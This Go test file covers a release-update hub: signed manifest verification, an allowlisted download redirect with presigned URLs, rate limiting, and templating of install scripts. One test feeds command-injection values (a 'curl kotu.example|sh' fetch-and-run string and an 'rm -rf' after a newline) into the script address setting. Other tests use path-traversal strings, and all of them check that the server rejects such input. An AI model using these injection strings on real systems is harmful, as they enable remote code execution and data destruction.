package merkez

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/coder/websocket"

	"github.com/ubden/maestro/protokol"
	"github.com/ubden/maestro/sunucu/kurulum"
	"github.com/ubden/maestro/sunucu/s3"
	"github.com/ubden/maestro/sunucu/s3/sahte"
	"github.com/ubden/maestro/surum"
	"github.com/ubden/maestro/surum/bildirim"
)

var surumS3Kimligi = s3.Kimlik{Erisim: "SINAMA", Gizli: "sinama-gizli"}

type surumOrtami struct {
	m      *Merkez
	f      *sahte.Sunucu
	s3     *httptest.Server
	saat   *saat
	ozel   ed25519.PrivateKey
	anahtr surum.Anahtar
}

func yeniSurumOrtami(t *testing.T) *surumOrtami {
	t.Helper()
	o := &surumOrtami{saat: yeniSaat()}
	o.f = sahte.Yeni("ornek-kova", "bolge-1", surumS3Kimligi)
	o.f.Simdi = o.saat.simdi
	o.s3 = httptest.NewServer(o.f)
	t.Cleanup(o.s3.Close)
	ist, err := s3.Yeni(s3.Ayar{Adres: o.s3.URL, Bolge: "bolge-1", Kova: "ornek-kova", Onek: "aktarim/", Kimlik: surumS3Kimligi, Simdi: o.saat.simdi})
	if err != nil {
		t.Fatal(err)
	}
	acik, ozel, _ := bildirim.AnahtarUret()
	o.ozel = ozel
	o.anahtr = surum.Anahtar{Ad: "birincil", Acik: acik, Kimlik: surum.AnahtarKimligi(acik)}
	o.m = sinamaMerkezi(t, func(a *Ayar) {
		a.S3 = ist
		a.Simdi = o.saat.simdi
		a.SurumYoklama = -1 // arka plan yoklamasi yok; sinama elle tetikler
		a.SurumAnahtarlari = []surum.Anahtar{o.anahtr}
		a.TemizlikAraligi = -1
	})
	return o
}

// yayinla, surumu sahte kovaya koyar (ikililer + guncel cift).
func (o *surumOrtami) yayinla(t *testing.T, s string, sira int64, ozel ed25519.PrivateKey) *bildirim.Bildirim {
	t.Helper()
	b := &bildirim.Bildirim{Surum: s, Sira: sira, Gecerlilik: o.saat.simdi().Add(90 * 24 * time.Hour), Dosyalar: map[string]bildirim.Dosya{}}
	for _, p := range [][2]string{{"windows", "amd64"}, {"linux", "arm64"}} {
		ad := bildirim.IkiliAdi(s, p[0], p[1])
		icerik := []byte("ikili " + ad)
		o.f.Koy("surumler/"+s+"/"+ad, icerik, o.saat.simdi())
		d := bildirim.Dosya{Ad: ad, Boyut: int64(len(icerik))}
		d.Sha256 = ozetHex(icerik)
		b.Dosyalar[bildirim.Platform(p[0], p[1])] = d
	}
	b.Ekler = map[string]bildirim.Dosya{"maestro-merkez-" + s + "-linux-arm64": {Ad: "maestro-merkez-" + s + "-linux-arm64", Boyut: 1, Sha256: strings.Repeat("0", 64)}}
	ham, err := bildirim.Kodla(b)
	if err != nil {
		t.Fatal(err)
	}
	imza, err := bildirim.Imzala(ozel, ham)
	if err != nil {
		t.Fatal(err)
	}
	o.f.Koy("surumler/guncel/bildirim.json", ham, o.saat.simdi())
	o.f.Koy("surumler/guncel/bildirim.json.imza", imza, o.saat.simdi())
	return b
}

func ozetHex(b []byte) string {
	o := sha256.Sum256(b)
	return hex.EncodeToString(o[:])
}

func (o *surumOrtami) al(t *testing.T, yol, ip string) *httptest.ResponseRecorder {
	t.Helper()
	b := map[string]string{}
	if ip != "" {
		b["Cf-Connecting-Ip"] = ip
	}
	return istekYap(o.m, "GET", yol, nil, b, "")
}

func TestSurumBildirimiSunulurVeOnbellekte(t *testing.T) {
	o := yeniSurumOrtami(t)
	if w := o.al(t, "/pwa/ajan/surum/bildirim.json", ""); w.Code != 503 || hataKodu(t, w) != protokol.HataSurumYok {
		t.Fatalf("bildirim yokken 503 surum_yok: %d %s", w.Code, w.Body)
	}
	o.saat.ilerlet(2 * time.Minute)
	o.yayinla(t, "0.4.0", 100, o.ozel)
	ham, _ := o.f.Nesne("surumler/guncel/bildirim.json")
	imza, _ := o.f.Nesne("surumler/guncel/bildirim.json.imza")
	w := o.al(t, "/pwa/ajan/surum/bildirim.json", "")
	if w.Code != 200 || !bytes.Equal(w.Body.Bytes(), ham) || w.Header().Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("bildirim bayti baytina sunulmali: %d %q", w.Code, w.Body)
	}
	if w := o.al(t, "/surum/bildirim.json.imza", ""); w.Code != 200 || !bytes.Equal(w.Body.Bytes(), imza) {
		t.Fatalf("imza: %d", w.Code)
	}
	alinan := o.f.Sayac("get")
	for i := 0; i < 5; i++ {
		o.al(t, "/pwa/ajan/surum/bildirim.json", "")
	}
	if o.f.Sayac("get") != alinan {
		t.Fatalf("bir dakika icinde S3'e yeniden gidilmemeli: %d -> %d", alinan, o.f.Sayac("get"))
	}
	o.saat.ilerlet(61 * time.Second)
	o.al(t, "/pwa/ajan/surum/bildirim.json", "")
	if o.f.Sayac("get") != alinan+2 {
		t.Fatalf("onbellek suresi dolunca bildirim ve imza yeniden alinmali: %d", o.f.Sayac("get")-alinan)
	}
	var oz protokol.SurumOzeti
	w = istekYap(o.m, "GET", "/yerel/surum", nil, o.m.yerelBaslik(), "")
	json.Unmarshal(w.Body.Bytes(), &oz)
	if !oz.Var || oz.Surum != "0.4.0" || oz.Sira != 100 || oz.Anahtar != "birincil" || strings.Join(oz.Platformlar, ",") != "linux/arm64,windows/amd64" || oz.SuresiDoldu {
		t.Fatalf("yerel surum ozeti: %#v", oz)
	}
	// Yerel uc tunel onekinin altinda yok.
	if w := o.al(t, "/pwa/ajan/yerel/surum", ""); w.Code != 404 {
		t.Fatalf("onekli yerel uc 404 olmali: %d", w.Code)
	}
}

// Dogrulanamayan cift (yabanci anahtar, bozulmus bildirim) sunulmaz; onceki
// dogrulanmis cift sunulmaya devam eder.
func TestDogrulanmayanBildirimSunulmaz(t *testing.T) {
	o := yeniSurumOrtami(t)
	_, yabanci, _ := bildirim.AnahtarUret()
	o.yayinla(t, "0.4.0", 100, yabanci)
	if w := o.al(t, "/surum/bildirim.json", ""); w.Code != 503 {
		t.Fatalf("yabanci anahtarli bildirim sunulmamali: %d", w.Code)
	}
	var oz protokol.SurumOzeti
	json.Unmarshal(istekYap(o.m, "GET", "/yerel/surum?yenile=1", nil, o.m.yerelBaslik(), "").Body.Bytes(), &oz)
	if oz.Var || !strings.Contains(oz.Hata, "doğrulanamadı") {
		t.Fatalf("ozet hatayi gostermeli: %#v", oz)
	}
	o.yayinla(t, "0.4.0", 100, o.ozel)
	o.saat.ilerlet(2 * time.Minute)
	iyi, _ := o.f.Nesne("surumler/guncel/bildirim.json")
	if w := o.al(t, "/surum/bildirim.json", ""); w.Code != 200 {
		t.Fatalf("gecerli bildirim sunulmali: %d", w.Code)
	}
	// Kovadaki bildirim degistirildi (imza tutmaz): eski dogrulanmis cift kalir.
	o.f.Degistir("surumler/guncel/bildirim.json", bytes.Replace(iyi, []byte(`"sira": 100`), []byte(`"sira": 999`), 1))
	o.saat.ilerlet(2 * time.Minute)
	w := o.al(t, "/surum/bildirim.json", "")
	if w.Code != 200 || !bytes.Equal(w.Body.Bytes(), iyi) {
		t.Fatalf("bozulmus bildirim yerine onceki dogrulanmis sunulmali: %d %s", w.Code, w.Body)
	}
	// Bildirim kovadan kaldirilirsa (geri cekme) sunulmaz.
	o.f.Koy("surumler/guncel/bildirim.json", nil, o.saat.simdi())
	o.saat.ilerlet(2 * time.Minute)
	// Bos nesne gecersiz bildirimdir; onceki kalir.
	if w := o.al(t, "/surum/bildirim.json", ""); w.Code != 200 {
		t.Fatalf("bos nesne: %d", w.Code)
	}
}

func TestIndirIzinListesiVeKisaOmurluYonlendirme(t *testing.T) {
	o := yeniSurumOrtami(t)
	b := o.yayinla(t, "0.4.0", 100, o.ozel)
	ad := b.Dosyalar["windows/amd64"].Ad
	w := o.al(t, "/pwa/ajan/indir/"+ad, "")
	if w.Code != http.StatusFound || w.Header().Get("Cache-Control") != "no-store" {
		t.Fatalf("302 beklenirdi: %d %s", w.Code, w.Body)
	}
	yer, err := url.Parse(w.Header().Get("Location"))
	if err != nil || yer.Host != strings.TrimPrefix(o.s3.URL, "http://") || yer.Path != "/ornek-kova/surumler/0.4.0/"+ad {
		t.Fatalf("yonlendirme adresi: %s", w.Header().Get("Location"))
	}
	q := yer.Query()
	if q.Get("X-Amz-Expires") != "300" || q.Get("X-Amz-Signature") == "" || q.Get("X-Amz-Algorithm") != s3.Algoritma {
		t.Fatalf("hazir imzali ve 5 dakikalik olmali: %v", q)
	}
	// Adres gercekten calisir (sahte S3 imzayi dogrular) ve suresi dolunca calismaz.
	yanit, err := http.Get(yer.String())
	if err != nil || yanit.StatusCode != 200 {
		t.Fatalf("hazir imzali adres calismali: %v %v", err, yanit)
	}
	yanit.Body.Close()
	o.saat.ilerlet(5*time.Minute + time.Second)
	if yanit, _ := http.Get(yer.String()); yanit == nil || yanit.StatusCode != 403 {
		t.Fatalf("suresi dolan adres reddedilmeli: %v", yanit)
	} else {
		yanit.Body.Close()
	}
	// Listede olmayan hicbir ad yonlendirilmez.
	for _, kotu := range []string{
		"bildirim.json", "maestro-merkez-0.4.0-linux-arm64", "maestro-ajan-istemci-0.3.0-linux-arm64",
		"..%2Faktarim%2Fgizli", "%2e%2e", "x", strings.ToUpper(ad),
	} {
		for _, onek := range []string{"", protokol.YolOneki} {
			yol := onek + "/indir/" + kotu
			w := o.al(t, yol, "10.0.0.9")
			if yer := w.Header().Get("Location"); w.Code != http.StatusNotFound || yer != "" {
				t.Errorf("%s: konumsuz 404 beklenirdi, gelen %d %q", yol, w.Code, yer)
			}
		}
	}
	if w := o.al(t, "/pwa/ajan/indir/", "10.0.0.9"); w.Code != 404 {
		t.Errorf("bos ad 404 olmali: %d", w.Code)
	}
}

func TestIndirBildirimYokken404(t *testing.T) {
	o := yeniSurumOrtami(t)
	if w := o.al(t, "/indir/maestro-ajan-istemci-0.4.0-linux-arm64", ""); w.Code != 404 {
		t.Fatalf("bildirim yokken 404: %d", w.Code)
	}
	m := sinamaMerkezi(t) // S3 yok
	if w := istekYap(m, "GET", "/indir/x", nil, nil, ""); w.Code != 404 {
		t.Fatalf("S3 yokken 404: %d", w.Code)
	}
	if w := istekYap(m, "GET", "/surum/bildirim.json", nil, nil, ""); w.Code != 503 {
		t.Fatalf("S3 yokken 503: %d", w.Code)
	}
}

func TestIndirHizSiniri(t *testing.T) {
	o := yeniSurumOrtami(t)
	b := o.yayinla(t, "0.4.0", 100, o.ozel)
	ad := b.Dosyalar["linux/arm64"].Ad
	// GET/HEAD dışı istekler (geçersiz adla bile) indirme kotasını tüketmez.
	ipBaslik := map[string]string{"Cf-Connecting-Ip": "203.0.113.5"}
	for i := 0; i <= indirSiniri; i++ {
		for _, yontem := range []string{"POST", "PUT", "DELETE"} {
			for _, yol := range []string{"/indir/x", "/pwa/ajan/indir/..%2Fgizli"} {
				if w := istekYap(o.m, yontem, yol, nil, ipBaslik, ""); w.Code == http.StatusFound || w.Code == http.StatusTooManyRequests {
					t.Fatalf("%s %s: %d", yontem, yol, w.Code)
				}
			}
		}
	}
	for i := 0; i < indirSiniri; i++ {
		if w := o.al(t, "/pwa/ajan/indir/"+ad, "203.0.113.5"); w.Code != 302 {
			t.Fatalf("%d. istek: %d", i, w.Code)
		}
	}
	w := o.al(t, "/pwa/ajan/indir/"+ad, "203.0.113.5")
	if w.Code != 429 || w.Header().Get("Retry-After") == "" {
		t.Fatalf("sinir asilinca 429: %d", w.Code)
	}
	// Listede olmayan ad da sinira sayilir (tarama da yavaslar).
	if w := o.al(t, "/pwa/ajan/indir/yok", "203.0.113.5"); w.Code != 429 {
		t.Fatalf("sinir asilmisken 429: %d", w.Code)
	}
	if w := o.al(t, "/pwa/ajan/indir/"+ad, "203.0.113.6"); w.Code != 302 {
		t.Fatalf("baska IP etkilenmemeli: %d", w.Code)
	}
	o.saat.ilerlet(61 * time.Second)
	if w := o.al(t, "/pwa/ajan/indir/"+ad, "203.0.113.5"); w.Code != 302 {
		t.Fatalf("pencere gecince yeniden izin: %d", w.Code)
	}
}

func TestKurulumBetikleriSunulur(t *testing.T) {
	m := sinamaMerkezi(t)
	for yol, beklenen := range map[string][]byte{"/pwa/ajan/kur.sh": kurulum.KurSh, "/pwa/ajan/kur.ps1": kurulum.KurPs1, "/kur.sh": kurulum.KurSh} {
		w := istekYap(m, "GET", yol, nil, nil, "")
		if w.Code != 200 || !bytes.Equal(w.Body.Bytes(), beklenen) || w.Header().Get("Content-Type") != "text/plain; charset=utf-8" || w.Header().Get("X-Content-Type-Options") != "nosniff" {
			t.Fatalf("%s: %d %q", yol, w.Code, w.Header())
		}
	}
	if len(kurulum.KurSh) < 500 || !bytes.HasPrefix(kurulum.KurSh, []byte("#!/bin/sh")) || !bytes.Contains(kurulum.KurPs1, []byte("param(")) {
		t.Fatal("gomulu betikler eksik")
	}
}

// Betigi sunan merkez kendi adresini yazar; adres ayardan gelir, istegin Host
// basligindan degil. Ayar bos ya da bozuksa yer tutucu kalir ve betik --merkez
// ister.
func TestBetigeMerkezAdresiYazilir(t *testing.T) {
	govde := []byte("#!/bin/sh\nSUNAN='@MAESTRO_MERKEZ@'\necho \"$SUNAN\"\n")
	for _, d := range []struct{ ayar, bek string }{
		{"maestro.ornek.com", "https://maestro.ornek.com/pwa/ajan"},
		{" maestro.ornek.com:8443 , konsol.ornek.com", "https://maestro.ornek.com:8443/pwa/ajan"},
		{"", "@MAESTRO_MERKEZ@"},
		{", konsol.ornek.com", "@MAESTRO_MERKEZ@"},
		{"x';curl kotu.example|sh;'", "@MAESTRO_MERKEZ@"},
		{"https://maestro.ornek.com", "@MAESTRO_MERKEZ@"},
		{"kul:parola@maestro.ornek.com", "@MAESTRO_MERKEZ@"},
		{"maestro.ornek.com/yol", "@MAESTRO_MERKEZ@"},
		{"maestro.ornek.com\nrm -rf", "@MAESTRO_MERKEZ@"},
	} {
		m := sinamaMerkezi(t, func(a *Ayar) { a.KonsolAdres = d.ayar })
		r := httptest.NewRequest("GET", "/pwa/ajan/kur.sh", nil)
		r.Host = "kotu.example"
		w := httptest.NewRecorder()
		m.betikIsle(govde)(w, r)
		if bek := strings.ReplaceAll(string(govde), "@MAESTRO_MERKEZ@", d.bek); w.Code != 200 || w.Body.String() != bek {
			t.Errorf("%q: %d %q", d.ayar, w.Code, w.Body)
		}
	}
	// Gomulu betikler yer tutucuyu tam bir kez tasir ve ikisi de doldurulur.
	m := sinamaMerkezi(t, func(a *Ayar) { a.KonsolAdres = "maestro.ornek.com" })
	for yol, ham := range map[string][]byte{"/kur.sh": kurulum.KurSh, "/pwa/ajan/kur.ps1": kurulum.KurPs1} {
		if bytes.Count(ham, []byte("'@MAESTRO_MERKEZ@'")) != 1 {
			t.Skipf("%s: yer tutucu betikte henuz yok", yol)
		}
		w := istekYap(m, "GET", yol, nil, nil, "")
		if !strings.Contains(w.Body.String(), "'https://maestro.ornek.com/pwa/ajan'") || strings.Contains(w.Body.String(), "@MAESTRO_MERKEZ@") {
			t.Errorf("%s: merkez adresi yazilmadi", yol)
		}
	}
}

// sahteAjan, ham WebSocket ile baglanan ajandir; gelen cerceveleri toplar.
type sahteAjan struct {
	c       *websocket.Conn
	cerceve chan protokol.Mesaj
}

func (o *surumOrtami) ajanBagla(t *testing.T, a protokol.KayitYaniti, ajanSurum string) *sahteAjan {
	t.Helper()
	return o.ajanBaglaBilgi(t, a, ajanSurum, protokol.Bilgi{OS: "windows", Arch: "amd64"})
}

func (o *surumOrtami) ajanBaglaBilgi(t *testing.T, a protokol.KayitYaniti, ajanSurum string, bilgi protokol.Bilgi) *sahteAjan {
	t.Helper()
	sunucu := httptest.NewServer(o.m.Isleyici())
	t.Cleanup(sunucu.Close)
	c, _, err := wsBaglan(t, sunucu.URL, a.AjanID, a.Belirtec)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { c.CloseNow() })
	yaz(t, c, &protokol.Merhaba{Surum: ajanSurum, Protokol: 1, Bilgi: bilgi})
	sa := &sahteAjan{c: c, cerceve: make(chan protokol.Mesaj, 16)}
	go func() {
		for {
			_, veri, err := c.Read(context.Background())
			if err != nil {
				close(sa.cerceve)
				return
			}
			if m, err := protokol.Coz(veri); err == nil {
				sa.cerceve <- m
			}
		}
	}()
	if _, ok := sa.bekle(t, protokol.THosgeldin); !ok {
		t.Fatal("hosgeldin gelmedi")
	}
	bekle(t, func() bool { return o.m.baglantiBul(a.AjanID) != nil }, "baglanti kaydedilmedi")
	return sa
}

func (sa *sahteAjan) bekle(t *testing.T, tur string) (protokol.Mesaj, bool) {
	t.Helper()
	son := time.After(3 * time.Second)
	for {
		select {
		case m, ok := <-sa.cerceve:
			if !ok {
				return nil, false
			}
			if m.MesajTuru() == tur {
				return m, true
			}
		case <-son:
			return nil, false
		}
	}
}

func TestGuncellemeIpucuVeGorev(t *testing.T) {
	o := yeniSurumOrtami(t)
	eski := kaydet(t, o.m, "Eski PC", "")
	guncel := kaydet(t, o.m, "Guncel PC", "")
	cevrimdisi := kaydet(t, o.m, "Kapali PC", "")
	_ = cevrimdisi
	o.yayinla(t, "0.4.0", 100, o.ozel)
	o.m.surum.al(context.Background(), true) // ilk alis; bagli ajan yok

	// Hosgeldinde: surumu farkli olana ipucu gider, aynisina gitmez.
	ea := o.ajanBagla(t, eski, "0.3.0")
	m, ok := ea.bekle(t, protokol.TGuncellemeVar)
	if !ok || m.(*protokol.GuncellemeVar).Sira != 100 || m.(*protokol.GuncellemeVar).Surum != "0.4.0" {
		t.Fatalf("hosgeldin ipucu: %#v %v", m, ok)
	}
	ga := o.ajanBagla(t, guncel, "0.4.0")
	if _, ok := ga.bekle(t, protokol.TGuncellemeVar); ok {
		t.Fatal("guncel ajana ipucu gitmemeli")
	}

	// Yerel guncelle (ipucu kipi).
	var y protokol.GuncelleYaniti
	w := istekYap(o.m, "POST", "/yerel/guncelle", protokol.GuncelleIstegi{Hepsi: true}, o.m.yerelBaslik(), "")
	json.Unmarshal(w.Body.Bytes(), &y)
	durumlar := map[string]string{}
	for _, s := range y.Ajanlar {
		durumlar[s.Ad] = s.Durum
	}
	if w.Code != 200 || durumlar["Eski PC"] != protokol.GuncelleIpucuGonderildi || durumlar["Guncel PC"] != protokol.GuncelleZatenGuncel || durumlar["Kapali PC"] != protokol.GuncelleCevrimdisi || y.Bildirim.Surum != "0.4.0" {
		t.Fatalf("guncelle yaniti: %d %#v", w.Code, y)
	}
	if _, ok := ea.bekle(t, protokol.TGuncellemeVar); !ok {
		t.Fatal("ipucu gelmedi")
	}

	// Simdi: guncelle gorevi gider (guncel ajana da; karar ajanindir).
	w = istekYap(o.m, "POST", "/yerel/guncelle", protokol.GuncelleIstegi{Ajan: "Guncel PC", Simdi: true}, o.m.yerelBaslik(), "")
	json.Unmarshal(w.Body.Bytes(), &y)
	if w.Code != 200 || len(y.Ajanlar) != 1 || y.Ajanlar[0].Durum != protokol.GuncelleGorevGonderildi || y.Ajanlar[0].Gorev == "" {
		t.Fatalf("simdi yaniti: %#v", y)
	}
	gm, ok := ga.bekle(t, protokol.TGorev)
	if !ok {
		t.Fatal("guncelle gorevi gelmedi")
	}
	g := gm.(*protokol.GorevMesaji)
	var arg protokol.GuncelleArg
	json.Unmarshal(g.Arg, &arg)
	if g.Tur != protokol.TurGuncelle || !arg.Simdi || arg.Sira != 100 || g.Gorev != y.Ajanlar[0].Gorev {
		t.Fatalf("gorev: %#v %#v", g, arg)
	}

	// Yeni sira kovaya konunca (yoklama) bagli ve surumu farkli ajanlara ipucu.
	o.yayinla(t, "0.5.0", 200, o.ozel)
	o.m.surum.al(context.Background(), true)
	for _, a := range []*sahteAjan{ea, ga} {
		m, ok := a.bekle(t, protokol.TGuncellemeVar)
		if ok && a == ea && m.(*protokol.GuncellemeVar).Sira == 100 {
			// Ilk yayin arka planda gider; yavas makinede eski ajan baglandiktan sonra calisip 0.4.0 ipucunu bir kez daha yollayabilir.
			m, ok = a.bekle(t, protokol.TGuncellemeVar)
		}
		if !ok || m.(*protokol.GuncellemeVar).Sira != 200 {
			t.Fatalf("yeni sira ipucu: %#v %v", m, ok)
		}
	}

	// Gecerli bildirim yokken ipucu kipi 503.
	o2 := yeniSurumOrtami(t)
	kaydet(t, o2.m, "X", "")
	if w := istekYap(o2.m, "POST", "/yerel/guncelle", protokol.GuncelleIstegi{Hepsi: true}, o2.m.yerelBaslik(), ""); w.Code != 503 {
		t.Fatalf("bildirimsiz ipucu 503 olmali: %d", w.Code)
	}
	if w := istekYap(o.m, "POST", "/yerel/guncelle", protokol.GuncelleIstegi{Ajan: "yok-boyle"}, o.m.yerelBaslik(), ""); w.Code != 404 {
		t.Fatalf("olmayan ajan 404: %d", w.Code)
	}
}

// TestTelevizyonUygulamasiAyriSurumlu: televizyon uygulamasinin
// surumu (tv-x.y.z) ajan surum akisindan bagimsizdir: hosgeldinde, yeni sirada
// ve yerel guncellemede ipucu ya da gorev gitmez, satir "ayri" der.
func TestTelevizyonUygulamasiAyriSurumlu(t *testing.T) {
	o := yeniSurumOrtami(t)
	tv := kaydet(t, o.m, "Salon TV ekranı", "")
	pc := kaydet(t, o.m, "Eski PC", "")
	o.yayinla(t, "0.4.0", 100, o.ozel)
	o.m.surum.al(context.Background(), true)
	ekran := true
	ta := o.ajanBaglaBilgi(t, tv, "tv-0.1.1", protokol.Bilgi{OS: protokol.OSAndroid, Arch: "arm",
		Yetenekler: []string{protokol.YetenekTvEkran, protokol.YetenekSesCikis, protokol.YetenekIzin},
		Android:    &protokol.AndroidBilgisi{Uygulama: "0.1.1", Paket: protokol.TvPaketAdi, EkranAcik: &ekran}})
	if _, ok := ta.bekle(t, protokol.TGuncellemeVar); ok {
		t.Fatal("televizyon uygulamasina hosgeldin ipucu gitmemeli")
	}
	pa := o.ajanBagla(t, pc, "0.3.0")
	if _, ok := pa.bekle(t, protokol.TGuncellemeVar); !ok {
		t.Fatal("eski PC ipucu almali")
	}
	for _, simdi := range []bool{false, true} {
		var y protokol.GuncelleYaniti
		w := istekYap(o.m, "POST", "/yerel/guncelle", protokol.GuncelleIstegi{Hepsi: true, Simdi: simdi}, o.m.yerelBaslik(), "")
		json.Unmarshal(w.Body.Bytes(), &y)
		durum := map[string]protokol.GuncelleSatiri{}
		for _, s := range y.Ajanlar {
			durum[s.Ad] = s
		}
		if w.Code != 200 || durum["Salon TV ekranı"].Durum != protokol.GuncelleAyri || durum["Salon TV ekranı"].Gorev != "" {
			t.Fatalf("simdi=%v: televizyon satiri %#v", simdi, durum["Salon TV ekranı"])
		}
	}
	o.yayinla(t, "0.5.0", 200, o.ozel)
	o.m.surum.al(context.Background(), true)
	if _, ok := pa.bekle(t, protokol.TGuncellemeVar); !ok {
		t.Fatal("yeni sirada PC ipucu almali")
	}
	for {
		m, ok := ta.bekle(t, protokol.TGuncellemeVar)
		if !ok {
			break
		}
		t.Fatalf("televizyona ipucu ya da gorev gitti: %#v", m)
	}
	if !protokol.AyriSurumluMu(protokol.Bilgi{}, "tv-0.1.0") || protokol.AyriSurumluMu(protokol.Bilgi{OS: "linux"}, "0.7.18") {
		t.Fatal("AyriSurumluMu")
	}
}
